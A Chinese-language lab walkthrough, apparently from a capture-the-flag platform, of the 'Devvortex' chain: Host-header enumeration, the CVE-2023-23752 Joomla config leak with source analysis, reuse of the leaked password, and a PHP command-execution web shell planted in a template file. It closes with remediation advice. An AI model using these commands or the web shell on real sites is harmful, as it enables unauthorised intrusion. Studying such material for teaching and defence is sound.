# Devvortex — Lab-level technical walkthrough

> 玩家端的专项 Writeup 已独立放在 `challenges/devvortex/writeup.md`，与 `challenges/devvortex/Devvortex.md` 一起同步到前端。本文件保留 Lab 级技术复现记录。


## 攻击路径与范围

本题复现 Devvortex 的 Web 初始访问路径：公开网站 `devvortex.test` → HTTP Host 枚举发现 `dev.devvortex.test` → Joomla 4.2.6 → CVE-2023-23752 未授权配置泄露 → 数据库凭据复用登录 Joomla Super User → Cassiopeia 模板编辑器写入 PHP → PHP-FPM 以 `www-data` 身份执行 → 读取 Web Flag。

本平台版本限定为 Web-only，只包含一个 Web Flag，不包含原始 Linux 机器后续的 SSH 凭据复用、用户切换、Apport 或 Root Flag。

## 1. 发现开发虚拟主机

先直接访问目标 IP 的公开网站，检查 Contact 页面中的业务联系信息：

```bash
$ curl -sS http://<TARGET>/contact.html | grep -Eo '[[:alnum:]._%+-]+@[[:alnum:].-]+'
hello@devvortex.test
```

联系邮箱给出了公司使用的基础域名。先在攻击沙箱中将公开站点映射到目标 IP，并验证解析结果：

~~~bash
$ printf '%s %s\\n' '<TARGET_IP>' 'devvortex.test' | sudo tee -a /etc/hosts
<TARGET_IP> devvortex.test
$ getent hosts devvortex.test
<TARGET_IP> devvortex.test
~~~

hosts 文件只负责名称解析。Nginx 可以让多个站点共用同一个 IP 和 TCP 端口，再根据 HTTP 请求中的 `Host` 请求头选择对应的虚拟主机。因此，发现隐藏站点时不需要预先把它写入 hosts 文件；枚举器只需对同一个目标发送不同的 Host 值。

```bash
$ ffuf -ac -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://devvortex.test/ -H 'Host: FUZZ.devvortex.test'
```

发现不同响应后，使用目标 IP 和 Host 头确认：

```bash
$ curl -i -H 'Host: dev.devvortex.test' http://<TARGET>/
```

该虚拟主机返回 Joomla 站点。这里的 `dev` 是一个普通子域名标签；一个有意义的子域名足以表达开发环境，不需要额外叠加多级域名。

## 2. 确认 Joomla 版本

检查 Joomla 对外提供的版本清单：

```bash
$ curl -sS -H 'Host: dev.devvortex.test' http://<TARGET>/administrator/manifests/files/joomla.xml
```

响应中的版本为 **4.2.6**。Joomla 官方公告将 4.0.0 至 4.2.7 列为 CVE-2023-23752 的受影响版本，修复版本为 4.2.8。参见 [Joomla 官方安全公告](https://developer.joomla.org/security-centre/894-20230201-core-improper-access-check-in-webservice-endpoints.html)。

## 3. 利用 Web Services 端点读取配置

Joomla 4 提供 Web Services API。检查应用配置端点：

```bash
$ curl -sS -H 'Host: dev.devvortex.test' -H 'Accept: application/vnd.api+json' 'http://<TARGET>/api/index.php/v1/config/application?public=true' | jq -r '.. | objects | to_entries[]? | select(.key == "user" or .key == "password" or .key == "db" or .key == "host") | "\(.key)=\(.value)"'
```

`Accept: application/vnd.api+json` 声明客户端希望接收 JSON:API 格式的响应，是内容协商要求，不是访问控制参数。漏洞的关键是 `public=true` 如何影响 Joomla API Router 的访问判断。

Joomla 4.2.6 的 `plugins/webservices/config/config.php` 将应用配置 GET 路由定义为默认非公开：

~~~php
$getDefaults = array_merge(['public' => false], $defaults);

$routes = [
    new Route(['GET'], 'v1/config/application', 'application.displayList', [], $getDefaults),
];
~~~

然而，4.2.6 的 `libraries/src/Router/ApiRouter.php::parseApiRoute()` 在匹配路由后，会将 URL 查询参数合并进路由变量：

~~~php
$vars = $route->getDefaults();

// ...

$vars = array_merge($vars, $query);
~~~

`array_merge()` 会让后一个数组中的同名字符串键覆盖前一个数组的值。因此，请求中的 `?public=true` 会覆盖路由定义的 `public => false`。

随后，`libraries/src/Application/ApiApplication.php` 依据路由变量决定是否要求 API 身份验证：

~~~php
if (!isset($route['vars']['public']) || $route['vars']['public'] === false) {
    if (!$this->login(array('username' => ''), array('silent' => true, 'action' => 'core.login.api'))) {
        throw new AuthenticationFailed();
    }
}
~~~

当客户端把 `public` 覆盖为 `true` 后，登录检查就会被跳过。匿名请求因此能够访问本应受到保护的应用配置。

Joomla 4.2.8 的修复是在合并前删除查询参数中的 `public`，让该访问属性只能由服务器端路由定义控制：

~~~php
if (array_key_exists('public', $query)) {
    unset($query['public']);
}
~~~

这才是 CVE-2023-23752 的具体根因：客户端查询参数覆盖了服务器端 API 路由的访问控制默认值，而不是 `Accept` 请求头造成了认证绕过。

源码对照：

- [Joomla 4.2.6 — Config Web Services 路由定义](https://github.com/joomla/joomla-cms/blob/4.2.6/plugins/webservices/config/config.php)
- [Joomla 4.2.6 — ApiRouter.php](https://github.com/joomla/joomla-cms/blob/4.2.6/libraries/src/Router/ApiRouter.php)
- [Joomla 4.2.6 — ApiApplication.php](https://github.com/joomla/joomla-cms/blob/4.2.6/libraries/src/Application/ApiApplication.php)
- [Joomla 4.2.8 — 修复后的 ApiRouter.php](https://github.com/joomla/joomla-cms/blob/4.2.8/libraries/src/Router/ApiRouter.php)
- [Joomla 官方安全公告](https://developer.joomla.org/security-centre/894-20230201-core-improper-access-check-in-webservice-endpoints.html)
响应中的 `user` 和 `password` 字段给出数据库连接账户和密码。本靶机中数据库账户名为 `lewis`，该账户密码同时被复用于 Joomla Super User 账户。数据库账户与 CMS 账户本来是不同的身份；攻击链能够继续，是因为应用部署时发生了凭据复用。

## 4. 使用泄露的凭据登录后台

访问 Joomla 管理入口：

```text
http://dev.devvortex.test/administrator/
```

使用用户名 `lewis` 和上一步泄露的密码登录。配置泄露由此转化为后台账户访问：并不是数据库用户名天然等于 Joomla 用户名，而是这台应用实际复用了同一组凭据。

## 5. 通过模板管理功能取得 PHP 执行

登录后进入 Joomla 的站点模板管理界面，打开 Cassiopeia 模板，并在文件列表中选择 `error.php`。

模板编辑器是 Joomla 提供的正常管理功能。拥有相应权限的管理员可以修改模板文件；模板目录中的 PHP 文件随后会由 PHP-FPM 处理。因此，取得具备模板编辑权限的后台账户后，攻击者可以把 PHP 代码写入一个可通过 HTTP 访问的文件。

在 `error.php` 文件开头、原有 Joomla PHP 代码之前，插入以下仅用于本地靶场验证的处理代码：

```php
<?php
if (isset($_GET['cmd'])) {
    header('Content-Type: text/plain');
    echo shell_exec($_GET['cmd']);
    exit;
}
?>
```

保存后，通过 HTTP 验证执行身份：

```bash
$ curl -sS -H 'Host: dev.devvortex.test' 'http://<TARGET>/templates/cassiopeia/error.php?cmd=id%20-un'
```

预期输出：

```text
www-data
```

这说明 PHP 代码由 Web 服务执行，当前系统身份为 `www-data`。随后读取 Web Flag：

```bash
$ curl -sS -H 'Host: dev.devvortex.test' 'http://<TARGET>/templates/cassiopeia/error.php?cmd=cat%20/home/www-data/user.txt'
```

提交返回的 `TTP{...}` Flag 即可完成本题。

需要区分漏洞边界：模板编辑器不是一个匿名 RCE 漏洞。攻击者先利用 CVE-2023-23752 读取敏感配置，再利用凭据复用取得高权限后台账户，最后滥用该账户原本就拥有的模板文件编辑能力，使 PHP 代码在 Web 服务上下文中执行。

## 根因与修复

- **CVE-2023-23752：** Joomla 4.0.0–4.2.7 的 Web Services 端点存在不正确的访问控制检查。应升级到修复版本，并确认敏感配置不会通过未认证 API 返回。
- **凭据复用：** 数据库账户与 CMS 管理账户不应共享密码；数据库凭据泄露不应直接转化为后台登录权限。
- **模板文件编辑：** 应严格限制可编辑 PHP 模板的后台账户，保护后台入口、启用 MFA、减少 Super User 账户，并审计模板文件变更。
- **Web 服务权限：** PHP-FPM 应以最小权限账户运行，避免 Web 服务账户读取无关敏感数据。
